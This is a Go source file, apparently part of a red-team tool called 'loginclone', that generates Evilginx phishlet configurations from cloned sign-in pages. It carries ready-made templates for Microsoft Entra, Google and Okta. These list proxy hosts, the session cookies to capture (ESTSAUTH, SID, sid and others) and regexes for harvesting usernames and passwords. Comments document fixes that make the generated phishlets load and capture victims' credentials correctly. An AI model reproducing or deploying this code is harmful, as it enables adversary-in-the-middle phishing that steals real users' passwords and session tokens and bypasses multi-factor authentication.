package loginclone

import (
	"fmt"
	"net/url"
	"strings"

	yaml "go.yaml.in/yaml/v2"
)

// ── Evilginx phishlet types ─────────────────────────────────────────────────

// Phishlet is the top-level Evilginx phishlet YAML structure. It maps directly
// to the phishlet format expected by Evilginx >= 3.2.0.
type Phishlet struct {
	Name   string `yaml:"name"`
	Author string `yaml:"author"`
	MinVer string `yaml:"min_ver"`

	ProxyHosts  []ProxyHost   `yaml:"proxy_hosts"`
	SubFilters  []SubFilter   `yaml:"sub_filters"`
	AuthTokens  []AuthToken   `yaml:"auth_tokens"`
	Credentials Credentials   `yaml:"credentials"`
	Login       PhishletLogin `yaml:"login"`
	// OMITTED WHEN EMPTY. All three are optional in Evilginx, and an
	// `js_inject: []` or `force_post: []` is noise in a file an operator has to
	// read and reason about — worse, the previous version emitted a force_post
	// that was structurally invalid, so an empty one is strictly better than
	// what was there.
	JSInject    []string    `yaml:"js_inject,omitempty"`
	ForcePost   []ForcePost `yaml:"force_post,omitempty"`
	LandingPath []string    `yaml:"landing_path,omitempty"`
}

// ProxyHost maps a phishing subdomain to the real origin.
type ProxyHost struct {
	PhishSub  string `yaml:"phish_sub"`
	OrigSub   string `yaml:"orig_sub"`
	Domain    string `yaml:"domain"`
	Session   bool   `yaml:"session"`
	IsLanding bool   `yaml:"is_landing"`
}

// SubFilter rewrites hostnames in proxied responses.
//
// `{hostname}` is NOT a template parameter of this generator — Evilginx
// substitutes it itself, with the ORIGINAL host in `search` and the PHISHING
// host in `replace`. An identical pair is therefore correct and is what the
// reference phishlet ships; it looks like a no-op and is not one.
type SubFilter struct {
	TriggersOn string   `yaml:"triggers_on"`
	OrigSub    string   `yaml:"orig_sub"`
	Domain     string   `yaml:"domain"`
	Search     string   `yaml:"search"`
	Replace    string   `yaml:"replace"`
	Mimes      []string `yaml:"mimes"`
	// RedirectOnly restricts the rewrite to Location headers instead of
	// applying it to response BODIES. The reference o365 phishlet uses it for
	// exactly one filter — the broad `https://{hostname}` one — and keeps a
	// narrower `href="https://{hostname}` for content. Rewriting every
	// occurrence of a hostname inside JavaScript is how a proxied login page
	// breaks, which is the reason that split exists.
	RedirectOnly bool `yaml:"redirect_only,omitempty"`
}

// AuthToken defines session cookies to capture from a domain.
type AuthToken struct {
	Domain string   `yaml:"domain"`
	Keys   []string `yaml:"keys"`
}

// Credentials maps form fields to username/password capture rules.
type Credentials struct {
	Username CredentialField `yaml:"username"`
	Password CredentialField `yaml:"password"`
}

// CredentialField is a single credential capture rule.
type CredentialField struct {
	Key    string `yaml:"key"`
	Search string `yaml:"search"`
	Type   string `yaml:"type"`
}

// PhishletLogin defines the landing domain and path pattern.
type PhishletLogin struct {
	Domain string `yaml:"domain"`
	Path   string `yaml:"path"`
}

// ForcePost injects fixed POST parameters into a matching request.
//
// THE SHAPE IS NOT A LIST OF NAMES, and the first version of this type made it
// one. Evilginx's loader (core/phishlet.go, ConfigForcePostForce) requires each
// entry to be a MAPPING with `key` and `value`, and errors with
// "force_post: missing force `key` field" otherwise — so every phishlet this
// generator produced was REFUSED AT LOAD TIME, in all four templates.
//
// The purpose was wrong too, not only the shape. `force` INJECTS a value the
// victim did not send; `search` is the condition that decides whether to do so.
// Forcing the credential keys would therefore have overwritten the very
// credentials being harvested. The real use is a persistence flag — o365's
// KMSI=1 — and the reference phishlet for o365 has no force_post at all, which
// is why none is emitted now.
type ForcePost struct {
	Path   string            `yaml:"path"`
	Search []ForcePostSearch `yaml:"search,omitempty"`
	Force  []ForcePostForce  `yaml:"force"`
	Type   string            `yaml:"type"`
}

// ForcePostSearch is the condition: this request carries this key matching this
// pattern.
type ForcePostSearch struct {
	Key    string `yaml:"key"`
	Search string `yaml:"search"`
}

// ForcePostForce is one injected parameter.
type ForcePostForce struct {
	Key   string `yaml:"key"`
	Value string `yaml:"value"`
}

// ── IdP template definitions ────────────────────────────────────────────────

// idpTemplate holds the well-known phishlet structure for a recognised IdP.
type idpTemplate struct {
	proxyHosts  []ProxyHost
	subFilters  []SubFilter
	authTokens  []AuthToken
	credentials Credentials
	loginDomain string
	loginPath   string
	forcePost   []ForcePost
	landingPath []string
	usernameKey string
	passwordKey string
}

var microsoftTemplate = idpTemplate{
	proxyHosts: []ProxyHost{
		{PhishSub: "login", OrigSub: "login", Domain: "microsoftonline.com", Session: true, IsLanding: true},
		{PhishSub: "aadcdn", OrigSub: "aadcdn", Domain: "msftauth.net", Session: false, IsLanding: false},
		{PhishSub: "logincdn", OrigSub: "logincdn", Domain: "msauth.net", Session: false, IsLanding: false},
	},
	// TWO FILTERS, matching the reference o365 phishlet: a NARROW one that
	// rewrites hostnames in href attributes, and the broad one restricted to
	// redirects. The first version shipped only the broad one applied to
	// bodies, which rewrites every occurrence of the hostname inside the
	// page's JavaScript as well.
	subFilters: []SubFilter{
		{
			TriggersOn: "login.microsoftonline.com", OrigSub: "login", Domain: "microsoftonline.com",
			Search: `href="https://{hostname}`, Replace: `href="https://{hostname}`,
			Mimes: []string{"text/html", "application/json", "application/javascript"},
		},
		{
			TriggersOn: "login.microsoftonline.com", OrigSub: "login", Domain: "microsoftonline.com",
			Search: "https://{hostname}", Replace: "https://{hostname}",
			Mimes: []string{"text/html", "application/json", "application/javascript"}, RedirectOnly: true,
		},
	},
	// TWO ENTRIES, AND THE LEADING DOT MATTERS. Taken from the reference o365
	// phishlet (kgretzky/evilginx2 2.4.0, phishlets/o365.yaml): ESTSAUTH and
	// ESTSAUTHPERSISTENT are set on the DOT domain, SignInStateCookie on the
	// host itself. The first version put all of them on the host without the
	// dot and left SignInStateCookie out entirely, so the cookie whose domain
	// attribute carries the dot would not have matched.
	authTokens: []AuthToken{
		{Domain: ".login.microsoftonline.com", Keys: []string{"ESTSAUTH", "ESTSAUTHPERSISTENT"}},
		{Domain: "login.microsoftonline.com", Keys: []string{"SignInStateCookie"}},
	},
	// The KEY IS A REGULAR EXPRESSION — Evilginx compiles it — so the reference
	// phishlet uses an alternation. The generator adds the field it actually
	// detected on the cloned page to this set rather than replacing it: the POST
	// that carries the credentials is not always the form that displayed them.
	credentials: Credentials{
		Username: CredentialField{Key: "(login|UserName)", Search: "(.*)", Type: "post"},
		Password: CredentialField{Key: "(passwd|Password)", Search: "(.*)", Type: "post"},
	},
	loginDomain: "login.microsoftonline.com",
	// A LITERAL PATH. Evilginx builds the login URL as
	// "https://" + domain + path and uses it verbatim, so a regexp fragment
	// here produces a URL nobody can open. The reference phishlet uses "/".
	loginPath:   "/",
	landingPath: []string{"/common/oauth2/v2.0/authorize"},
	usernameKey: "loginfmt",
	passwordKey: "passwd",
}

var googleTemplate = idpTemplate{
	proxyHosts: []ProxyHost{
		{PhishSub: "accounts", OrigSub: "accounts", Domain: "google.com", Session: true, IsLanding: true},
		{PhishSub: "ssl", OrigSub: "ssl", Domain: "gstatic.com", Session: false, IsLanding: false},
		{PhishSub: "www", OrigSub: "www", Domain: "gstatic.com", Session: false, IsLanding: false},
	},
	// Same split as the Microsoft template, for the same reason.
	subFilters: []SubFilter{
		{
			TriggersOn: "accounts.google.com", OrigSub: "accounts", Domain: "google.com",
			Search: `href="https://{hostname}`, Replace: `href="https://{hostname}`,
			Mimes: []string{"text/html", "application/json", "application/javascript"},
		},
		{
			TriggersOn: "accounts.google.com", OrigSub: "accounts", Domain: "google.com",
			Search: "https://{hostname}", Replace: "https://{hostname}",
			Mimes: []string{"text/html", "application/json", "application/javascript"}, RedirectOnly: true,
		},
	},
	authTokens: []AuthToken{
		{Domain: "accounts.google.com", Keys: []string{"SID", "HSID", "SSID", "APISID", "SAPISID", "OSID"}},
	},
	credentials: Credentials{
		Username: CredentialField{Key: "identifier", Search: "(.*)", Type: "post"},
		Password: CredentialField{Key: "Passwd", Search: "(.*)", Type: "post"},
	},
	loginDomain: "accounts.google.com",
	// Literal, for the same reason as Microsoft's. No force_post: there is no
	// verified persistence parameter for this flow, and emitting an unverified
	// one is how the previous version shipped a phishlet that could not load.
	loginPath:   "/ServiceLogin",
	landingPath: []string{"/o/oauth2/v2/auth", "/ServiceLogin"},
	usernameKey: "Email",
	passwordKey: "Passwd",
}

var oktaTemplate = idpTemplate{
	proxyHosts: []ProxyHost{
		// The orig_sub and domain are filled dynamically from the discovered URL.
	},
	subFilters: []SubFilter{},
	authTokens: []AuthToken{
		// Filled dynamically — domain depends on the Okta org.
	},
	credentials: Credentials{
		Username: CredentialField{Key: "username", Search: "(.*)", Type: "post"},
		Password: CredentialField{Key: "password", Search: "(.*)", Type: "post"},
	},
	loginPath:   "/login/login.htm",
	landingPath: []string{"/oauth2/v1/authorize", "/login/login.htm"},
	usernameKey: "username",
	passwordKey: "password",
}

// ── Phishlet generation ─────────────────────────────────────────────────────

// GeneratePhishlet produces an Evilginx phishlet YAML from a Clone result. It
// identifies the IdP from the final URL, applies the matching template, maps
// the discovered form fields to credential capture rules, and serialises the
// result. For unrecognised IdPs it generates a best-effort generic phishlet
// from the form fields and URL structure.
func GeneratePhishlet(result *Result) ([]byte, error) {
	if result == nil {
		return nil, fmt.Errorf("nil result")
	}
	if result.FinalURL == "" && result.TargetURL == "" {
		return nil, fmt.Errorf("result has no target or final URL")
	}

	targetURL := result.FinalURL
	if targetURL == "" {
		targetURL = result.TargetURL
	}

	brand := detectBrand(targetURL, result.PageTitle)
	p := buildPhishletFromBrand(brand, targetURL, result)

	out, err := yaml.Marshal(p)
	if err != nil {
		return nil, fmt.Errorf("marshal phishlet YAML: %w", err)
	}

	return out, nil
}

// buildPhishletFromBrand selects the IdP template and customises it from the
// clone result.
func buildPhishletFromBrand(brand, targetURL string, result *Result) *Phishlet {
	switch brand {
	case "microsoft":
		return buildMicrosoftPhishlet(targetURL, result)
	case "google":
		return buildGooglePhishlet(targetURL, result)
	case "okta":
		return buildOktaPhishlet(targetURL, result)
	default:
		return buildGenericPhishlet(targetURL, result)
	}
}

func buildMicrosoftPhishlet(targetURL string, result *Result) *Phishlet {
	t := microsoftTemplate

	// Override credential keys if the form fields reveal different names.
	usernameKey, passwordKey := detectCredentialKeys(result.FormFields, t.usernameKey, t.passwordKey)
	t.credentials.Username.Key = mergeCredentialKey(t.credentials.Username.Key, usernameKey)
	t.credentials.Password.Key = mergeCredentialKey(t.credentials.Password.Key, passwordKey)

	// A LITERAL PATH, not a regexp — see literalLoginPath.
	loginPath := literalLoginPath(targetURL, t.loginPath)

	return &Phishlet{
		Name:   slugFromResult(result),
		Author: "loginclone",
		MinVer: "3.2.0",

		ProxyHosts:  t.proxyHosts,
		SubFilters:  t.subFilters,
		AuthTokens:  t.authTokens,
		Credentials: t.credentials,
		Login:       PhishletLogin{Domain: t.loginDomain, Path: loginPath},
		// The landing path has to agree with the login path, or the lure points
		// at the generic endpoint while the clone came from a tenant-specific
		// one. The template's paths stay as additional candidates.
		LandingPath: mergeLandingPaths(loginPath, t.landingPath),
	}
}

func buildGooglePhishlet(targetURL string, result *Result) *Phishlet {
	t := googleTemplate

	usernameKey, passwordKey := detectCredentialKeys(result.FormFields, t.usernameKey, t.passwordKey)
	t.credentials.Username.Key = mergeCredentialKey(t.credentials.Username.Key, usernameKey)
	t.credentials.Password.Key = mergeCredentialKey(t.credentials.Password.Key, passwordKey)

	// A LITERAL PATH, not a regexp — see literalLoginPath.
	loginPath := literalLoginPath(targetURL, t.loginPath)

	return &Phishlet{
		Name:   slugFromResult(result),
		Author: "loginclone",
		MinVer: "3.2.0",

		ProxyHosts:  t.proxyHosts,
		SubFilters:  t.subFilters,
		AuthTokens:  t.authTokens,
		Credentials: t.credentials,
		Login:       PhishletLogin{Domain: t.loginDomain, Path: loginPath},
		// The landing path has to agree with the login path, or the lure points
		// at the generic endpoint while the clone came from a tenant-specific
		// one. The template's paths stay as additional candidates.
		LandingPath: mergeLandingPaths(loginPath, t.landingPath),
	}
}

func buildOktaPhishlet(targetURL string, result *Result) *Phishlet {
	t := oktaTemplate

	// Derive the Okta org host from the URL.
	oktaHost := ""
	oktaDomain := ""
	oktaSub := ""
	if u, err := url.Parse(targetURL); err == nil {
		oktaHost = u.Host
		// Split into subdomain and domain (e.g. "companyname.okta.com" →
		// sub="companyname", domain="okta.com").
		parts := strings.SplitN(oktaHost, ".", 2)
		if len(parts) == 2 {
			oktaSub = parts[0]
			oktaDomain = parts[1]
		} else {
			oktaDomain = oktaHost
		}
	}

	usernameKey, passwordKey := detectCredentialKeys(result.FormFields, t.usernameKey, t.passwordKey)
	t.credentials.Username.Key = mergeCredentialKey(t.credentials.Username.Key, usernameKey)
	t.credentials.Password.Key = mergeCredentialKey(t.credentials.Password.Key, passwordKey)

	// A LITERAL PATH, not a regexp — see literalLoginPath.
	loginPath := literalLoginPath(targetURL, t.loginPath)

	proxyHosts := []ProxyHost{
		{PhishSub: oktaSub, OrigSub: oktaSub, Domain: oktaDomain, Session: true, IsLanding: true},
	}

	subFilters := []SubFilter{
		{
			TriggersOn: oktaHost,
			OrigSub:    oktaSub,
			Domain:     oktaDomain,
			Search:     "{hostname}",
			Replace:    "{hostname}",
			Mimes:      []string{"text/html", "application/json", "application/javascript"},
		},
	}

	authTokens := []AuthToken{
		{Domain: oktaHost, Keys: []string{"sid", "idx", "DT"}},
	}

	return &Phishlet{
		Name:   slugFromResult(result),
		Author: "loginclone",
		MinVer: "3.2.0",

		ProxyHosts:  proxyHosts,
		SubFilters:  subFilters,
		AuthTokens:  authTokens,
		Credentials: t.credentials,
		Login:       PhishletLogin{Domain: oktaHost, Path: loginPath},
		// The landing path has to agree with the login path, or the lure points
		// at the generic endpoint while the clone came from a tenant-specific
		// one. The template's paths stay as additional candidates.
		LandingPath: mergeLandingPaths(loginPath, t.landingPath),
	}
}

func buildGenericPhishlet(targetURL string, result *Result) *Phishlet {
	host := ""
	domain := ""
	sub := ""
	path := "/"
	if u, err := url.Parse(targetURL); err == nil {
		host = u.Host
		path = u.Path
		parts := strings.SplitN(host, ".", 2)
		if len(parts) == 2 {
			sub = parts[0]
			domain = parts[1]
		} else {
			domain = host
		}
	}

	// Best-effort credential field detection from form fields.
	usernameKey, passwordKey := detectCredentialKeys(result.FormFields, "username", "password")

	proxyHosts := []ProxyHost{
		{PhishSub: sub, OrigSub: sub, Domain: domain, Session: true, IsLanding: true},
	}

	subFilters := []SubFilter{
		{
			TriggersOn: host,
			OrigSub:    sub,
			Domain:     domain,
			Search:     "{hostname}",
			Replace:    "{hostname}",
			Mimes:      []string{"text/html", "application/json", "application/javascript"},
		},
	}

	// Generic auth tokens — capture common session cookie names.
	authTokens := []AuthToken{
		{Domain: host, Keys: []string{"session", "sid", "token", "auth"}},
	}

	loginPath := literalLoginPath(targetURL, path)

	return &Phishlet{
		Name:   slugFromResult(result),
		Author: "loginclone",
		MinVer: "3.2.0",

		ProxyHosts: proxyHosts,
		SubFilters: subFilters,
		AuthTokens: authTokens,
		Credentials: Credentials{
			Username: CredentialField{Key: usernameKey, Search: "(.*)", Type: "post"},
			Password: CredentialField{Key: passwordKey, Search: "(.*)", Type: "post"},
		},
		Login:       PhishletLogin{Domain: host, Path: loginPath},
		LandingPath: []string{path},
	}
}

// ── Helpers ─────────────────────────────────────────────────────────────────

// mergeLandingPaths puts the clone's own path first and keeps the template's.
//
// Evilginx builds the lure URL from a landing path, so it must be one the
// target actually serves. A tenant-specific clone that landed on
// /<tenant>/oauth2/authorize but advertised /common/oauth2/v2.0/authorize sends
// the victim to the unbranded page — the opposite of what cloning it was for.
func mergeLandingPaths(loginPath string, templatePaths []string) []string {
	out := []string{loginPath}
	for _, p := range templatePaths {
		if p != loginPath {
			out = append(out, p)
		}
	}
	return out
}

// mergeCredentialKey unions a template's known keys with the one detected on
// the cloned page.
//
// THE FIELD IS A REGULAR EXPRESSION — Evilginx compiles it — and the reference
// o365 phishlet uses that: `(login|UserName)`. Replacing it with the single
// detected field makes it NARROWER, which matters because the POST that carries
// the credentials is not always the form that displayed them: Entra's form field
// is `loginfmt` and its POST to /common/login carries `login`. A template that
// knew both and a detection that found one should end up knowing both.
//
// Evilginx matches the key with an UNANCHORED regexp, so `login` already
// matches `loginfmt`; the union is still worth building because the reverse is
// not true, and because a provider the template does not cover contributes only
// what was detected.
func mergeCredentialKey(templateKey, detected string) string {
	have := map[string]bool{}
	var parts []string
	add := func(s string) {
		s = strings.TrimSpace(s)
		if s == "" || have[s] {
			return
		}
		have[s] = true
		parts = append(parts, s)
	}
	// Unwrap an existing alternation so the result does not nest groups.
	k := strings.TrimSpace(templateKey)
	if strings.HasPrefix(k, "(") && strings.HasSuffix(k, ")") && !strings.ContainsAny(k[1:len(k)-1], "()") {
		for _, s := range strings.Split(k[1:len(k)-1], "|") {
			add(s)
		}
	} else {
		add(k)
	}
	add(detected)

	if len(parts) == 0 {
		return detected
	}
	if len(parts) == 1 {
		return parts[0]
	}
	return "(" + strings.Join(parts, "|") + ")"
}

// literalLoginPath returns the URL's path, with no query string and no regexp.
//
// WHY THIS EXISTS. All four builders appended "?.*" to the path, making it a
// regular expression — and Evilginx's `login.path` is not one. It builds the
// login URL as "https://" + domain + path (GetLoginUrl) and uses the result
// verbatim, so every phishlet this generator produced carried a login URL
// nobody could open. The reference o365 phishlet (evilginx2 2.4.0) uses "/".
//
// The query string goes too, and for a separate reason: it carries the
// client_id and redirect_uri of the request the CLONE was taken from, which
// belong to that moment and not to the lure.
func literalLoginPath(targetURL, fallback string) string {
	path := fallback
	if u, err := url.Parse(targetURL); err == nil && u.Path != "" && u.Path != "/" {
		path = u.Path
	}
	if path == "" {
		path = "/"
	}
	if path[0] != '/' {
		path = "/" + path
	}
	return path
}

// detectCredentialKeys picks the form fields a victim actually types into.
//
// THREE FAULTS IN THE FIRST VERSION, and they compounded:
//
//  1. THE DEFAULT WAS USED AS THE "NOT SET YET" SENTINEL —
//     `if usernameKey == defaultUser { usernameKey = f.Name }`. For the
//     Microsoft template the default IS "loginfmt", which is also the first
//     field that matches, so the guard never latched: every later match
//     overwrote it and the LAST one won.
//  2. HIDDEN FIELDS WERE CANDIDATES. Every Entra login page carries a hidden
//     input named `NewUser`, whose name contains "user" — so on a real branded
//     tenant the generated phishlet captured `NewUser` instead of `loginfmt`.
//     Measured on a live clone: 22 form fields, two username-ish matches
//     (loginfmt and NewUser), last-wins picked the hidden one. Evilginx would
//     have loaded that happily and produced sessions with an empty username.
//  3. A SUBSTRING MATCH TREATED ALL NAMES AS EQUAL. "user" matching anywhere in
//     a name is far too loose to be a tie-breaker.
//
// The rule now: a credential field is one the victim can TYPE INTO, so hidden
// and submit inputs are not candidates at all; an input whose TYPE says what it
// is (email, password) beats a name match; and among name matches the earliest
// entry in the priority list wins, not the last field in the document.
func detectCredentialKeys(fields []FormField, defaultUser, defaultPass string) (string, string) {
	// Most specific first — the index in these lists is the score.
	usernameNames := []string{"loginfmt", "identifier", "login", "email", "username", "user"}
	passwordNames := []string{"passwd", "password", "credential", "pass"}

	bestUser, bestUserScore := "", 1<<30
	bestPass, bestPassScore := "", 1<<30

	score := func(names []string, name, id string) int {
		n, i := strings.ToLower(name), strings.ToLower(id)
		for k, want := range names {
			if n == want || i == want {
				return k // an exact name is worth more than a substring
			}
		}
		for k, want := range names {
			if strings.Contains(n, want) || strings.Contains(i, want) {
				return len(names) + k
			}
		}
		return -1
	}

	for _, f := range fields {
		// NOT A CANDIDATE: a victim cannot type into it.
		switch strings.ToLower(f.Type) {
		case "hidden", "submit", "button", "image", "reset", "checkbox", "radio", "file":
			continue
		}
		name := f.Name
		if name == "" {
			name = f.ID
		}
		if name == "" {
			continue
		}

		// A declared type is the strongest signal there is: it is what the
		// browser itself was told the field means.
		if strings.EqualFold(f.Type, "password") {
			if bestPassScore > -1 {
				bestPass, bestPassScore = name, -1
			}
			continue
		}
		if strings.EqualFold(f.Type, "email") {
			if bestUserScore > -1 {
				bestUser, bestUserScore = name, -1
			}
			continue
		}

		if s := score(usernameNames, f.Name, f.ID); s >= 0 && s < bestUserScore {
			bestUser, bestUserScore = name, s
		}
		if s := score(passwordNames, f.Name, f.ID); s >= 0 && s < bestPassScore {
			bestPass, bestPassScore = name, s
		}
	}

	if bestUser == "" {
		bestUser = defaultUser
	}
	if bestPass == "" {
		bestPass = defaultPass
	}
	return bestUser, bestPass
}

// containsAny returns true if s contains any of the substrings.
func containsAny(s string, subs []string) bool {
	for _, sub := range subs {
		if strings.Contains(s, strings.ToLower(sub)) {
			return true
		}
	}
	return false
}

// slugFromResult derives a short phishlet name from the clone result.
func slugFromResult(result *Result) string {
	u := result.FinalURL
	if u == "" {
		u = result.TargetURL
	}
	parsed, err := url.Parse(u)
	if err != nil || parsed.Host == "" {
		return "target"
	}
	// THE BRAND, NOT THE SUBDOMAIN. The first label of the host gave
	// "login.microsoftonline.com" → "login", which names nothing: every IdP's
	// sign-in host starts with it. Evilginx ignores this field (it takes the
	// phishlet's name from the FILENAME), so this was never a load problem —
	// but the file is what an operator opens, and "name: login" tells them
	// less than nothing.
	slug := detectBrand(u, result.PageTitle)
	if slug == "" {
		parts := strings.SplitN(parsed.Host, ".", 2)
		slug = parts[0]
	}
	slug = safeRe.ReplaceAllString(slug, "_")
	if slug == "" {
		slug = "target"
	}
	return slug
}

// ── Rest gaps ───────────────────────────────────────────────────────────────

// PhishletRestGaps documents limitations of the phishlet generator.
func PhishletRestGaps() []string {
	return []string{
		"The generated phishlet is a STARTING POINT, not a production config. Manual tuning of proxy_hosts, sub_filters and auth_tokens is required for real deployments.",
		"Only Microsoft Entra, Google Workspace and Okta have dedicated IdP templates. All other IdPs get a best-effort generic phishlet.",
		"Auth token cookie names are GUESSED from known defaults; the real cookie names depend on IdP version and configuration.",
		"Credential field mapping relies on the form fields extracted at clone time. Multi-step login flows (Google, some Okta orgs) may need manual force_post tuning.",
		"The generic phishlet does NOT discover CDN subdomains (fonts, scripts, images). These must be added to proxy_hosts manually or the page will look broken.",
		"PingOne phishlet templates are not yet implemented; PingOne targets fall through to the generic generator.",
		"js_inject is always empty. Operators should add their own hooks (e.g. browserhook JS) as needed.",
		"The generated YAML does not include Evilginx lure configuration — lures are deployment-time settings, not phishlet properties.",
	}
}
